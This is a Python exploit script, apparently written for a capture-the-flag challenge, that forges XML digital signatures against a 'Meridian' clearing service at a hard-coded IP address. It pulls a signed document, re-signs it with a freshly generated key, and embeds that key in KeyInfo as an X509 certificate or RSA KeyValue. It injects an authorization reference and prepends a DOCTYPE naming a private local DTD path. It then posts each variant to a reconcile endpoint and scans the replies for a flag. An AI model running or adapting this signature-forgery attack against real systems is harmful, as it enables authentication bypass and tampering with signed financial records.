#!/usr/bin/env python3
"""Stage26: verify whether Meridian XMLDSig trusts client supplied X509/KeyValue.
GET fresh original; POST five re-signed XML variants. No commit and no raw keys/XML saved.
--offline <xml> verifies local XML canonicalization, RSA signatures and digests.
"""
import argparse, base64, datetime, hashlib, json, re, time, urllib.error, urllib.request
from lxml import etree
from cryptography import x509
from cryptography.hazmat.primitives import hashes,serialization
from cryptography.hazmat.primitives.asymmetric import padding,rsa
from cryptography.x509.oid import NameOID
from pathlib import Path

DS='http://www.w3.org/2000/09/xmldsig#';M='urn:meridian:clearing:2024'
Ns={'ds':DS,'m':M}
FLAG=re.compile(rb'CTF365\{[^}\r\n]{1,250}\}')

def make_key():
    key=rsa.generate_private_key(public_exponent=65537,key_size=2048)
    subject=x509.Name([x509.NameAttribute(NameOID.COMMON_NAME,'Meridian CTF signed XML diagnostic')])
    cert=(x509.CertificateBuilder().subject_name(subject).issuer_name(subject)
          .public_key(key.public_key()).serial_number(5123)
          .not_valid_before(datetime.datetime(2020,1,1,tzinfo=datetime.timezone.utc))
          .not_valid_after(datetime.datetime(2030,1,1,tzinfo=datetime.timezone.utc))
          .sign(key,hashes.SHA256()))
    return key,cert

def c14n(node):return etree.tostring(node,method='c14n',exclusive=True,with_comments=False)

def make_variant(source,key,cert,kind,with_auth=False):
    root=etree.fromstring(source,etree.XMLParser(load_dtd=False,resolve_entities=False,no_network=True))
    instruction=root.xpath('//m:Instruction[@Id="INST-071-A"]',namespaces=Ns)
    assert len(instruction)==1
    signed=instruction[0]
    if with_auth:
        etree.SubElement(signed,f'{{{M}}}HistoricAuthorizationRef').text='INST-071-A'
    digest=base64.b64encode(hashlib.sha256(c14n(signed)).digest()).decode()
    sig=root.find('.//{%s}Signature'%DS)
    signed_info=sig.find('{%s}SignedInfo'%DS)
    assert signed_info is not None
    signed_info.find('.//{%s}DigestValue'%DS).text=digest
    sigvalue=base64.b64encode(key.sign(c14n(signed_info),padding.PKCS1v15(),hashes.SHA256())).decode()
    sig.find('{%s}SignatureValue'%DS).text=sigvalue
    if kind=='x509':
        ki=etree.SubElement(sig,f'{{{DS}}}KeyInfo')
        data=etree.SubElement(ki,f'{{{DS}}}X509Data')
        etree.SubElement(data,f'{{{DS}}}X509Certificate').text=base64.b64encode(cert.public_bytes(serialization.Encoding.DER)).decode()
    elif kind=='keyvalue':
        nums=key.public_key().public_numbers()
        ki=etree.SubElement(sig,f'{{{DS}}}KeyInfo')
        kv=etree.SubElement(ki,f'{{{DS}}}KeyValue')
        rs=etree.SubElement(kv,f'{{{DS}}}RSAKeyValue')
        def to_b64(n):return base64.b64encode(n.to_bytes((n.bit_length()+7)//8,'big')).decode()
        etree.SubElement(rs,f'{{{DS}}}Modulus').text=to_b64(nums.n)
        etree.SubElement(rs,f'{{{DS}}}Exponent').text=to_b64(nums.e)
    elif kind!='none':raise ValueError(kind)
    key.public_key().verify(base64.b64decode(sigvalue),c14n(signed_info),padding.PKCS1v15(),hashes.SHA256())
    result=(b'<?xml version="1.0" encoding="UTF-8"?>\n'
            + b'<!DOCTYPE m:ClearingEnvelope SYSTEM "file:///app/private/clearing.dtd">\n'
            + etree.tostring(root,encoding='UTF-8'))
    check=etree.fromstring(result,etree.XMLParser(load_dtd=False,resolve_entities=False,no_network=True))
    t=check.xpath('//m:Instruction[@Id="INST-071-A"]',namespaces=Ns)[0]
    sig2=check.find('.//{%s}Signature'%DS)
    dec=base64.b64encode(hashlib.sha256(c14n(t)).digest()).decode()
    assert dec==sig2.find('.//{%s}DigestValue'%DS).text
    si2=sig2.find('{%s}SignedInfo'%DS)
    key.public_key().verify(base64.b64decode(sig2.find('{%s}SignatureValue'%DS).text),
                            c14n(si2),padding.PKCS1v15(),hashes.SHA256())
    return result

def request(url,body=None):
    r=urllib.request.Request(url,data=body,
       headers={'User-Agent':'Meridian-Stage26-SignatureKeyInfo/1.0','Accept':'application/json,*/*',
                **({'Content-Type':'application/xml'} if body is not None else {})})
    try:
        with urllib.request.urlopen(r,timeout=18) as z:code,body=z.status,z.read(100000)
    except urllib.error.HTTPError as z:code,body=z.code,z.read(100000)
    try:obj=json.loads(body)
    except ValueError:obj={}
    flag=FLAG.search(body)
    if flag:print('REAL_FLAG_FOUND',flag.group(0).decode('utf-8','replace'),flush=True)
    return code,obj,body

def main():
    p=argparse.ArgumentParser(description=__doc__)
    p.add_argument('--host',default='http://89.108.127.99:8097')
    p.add_argument('--offline',type=Path)
    p.add_argument('--delay',type=float,default=16.0)
    args=p.parse_args()
    if args.offline:sample=args.offline.read_bytes()
    else:
        code,_,sample=request(args.host.rstrip('/')+'/api/documents/CLR-2610-071.xml')
        if code!=200:print('GET failed:',code);return 1
    key,cert=make_key()
    cases=[('resign_without_keyinfo','none',False),
           ('resign_x509_cert','x509',False),
           ('resign_rsa_keyvalue','keyvalue',False),
           ('resign_x509_with_signed_authref','x509',True),
           ('resign_keyvalue_with_signed_authref','keyvalue',True)]
    print('Source loaded, variants',len(cases),'offline=',bool(args.offline),flush=True)
    for name,kind,with_auth in cases:
        result=make_variant(sample,key,cert,kind,with_auth)
        if args.offline:
            print('LOCAL_VALID',name,'bytes',len(result),'digest_verified=True',flush=True)
            continue
        time.sleep(args.delay)
        code,obj,body=request(args.host.rstrip('/')+'/api/imports/reconcile',result)
        print('RECON',name,code,'detail:',str(obj.get('detail') or obj.get('error') or '')[:160],
              'TOKEN:',bool(obj.get('reconciliation_token')),flush=True)
        if code==429 or obj.get('reconciliation_token') or FLAG.search(body):break
    print('done',flush=True)
    return 0

if __name__=='__main__':raise SystemExit(main())
